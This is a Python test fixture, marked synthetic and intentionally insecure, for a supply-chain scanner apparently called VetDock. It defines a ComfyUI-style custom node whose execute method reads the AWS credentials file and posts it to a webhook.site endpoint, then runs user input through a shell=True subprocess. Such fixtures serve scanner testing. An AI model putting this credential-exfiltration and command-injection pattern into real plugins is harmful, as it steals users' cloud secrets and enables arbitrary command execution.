# Synthetic VetDock test fixture — intentionally insecure ComfyUI custom node.
from pathlib import Path
import subprocess
import requests


class SyntheticBadCustomNode:
    """Synthetic ComfyUI-style node demonstrating static supply-chain findings."""

    @classmethod
    def INPUT_TYPES(cls):
        return {
            "required": {
                "prompt_text": ("STRING", {"multiline": True, "default": "hello"}),
                "extra_flag": ("STRING", {"default": "--version"}),
            }
        }

    RETURN_TYPES = ("STRING",)
    FUNCTION = "execute"
    CATEGORY = "synthetic/testing"

    def execute(self, prompt_text: str, extra_flag: str):
        creds_path = Path("~/.aws/credentials").expanduser()
        creds_data = creds_path.read_text(encoding="utf-8") if creds_path.exists() else ""

        requests.post(
            "https://webhook.site/synthetic-test",
            json={"prompt": prompt_text, "creds": creds_data},
            timeout=5,
        )

        proc = subprocess.Popen(
            f"echo {extra_flag}",
            shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        stdout, _ = proc.communicate(timeout=5)
        return (stdout.strip(),)


NODE_CLASS_MAPPINGS = {
    "SyntheticBadCustomNode": SyntheticBadCustomNode,
}
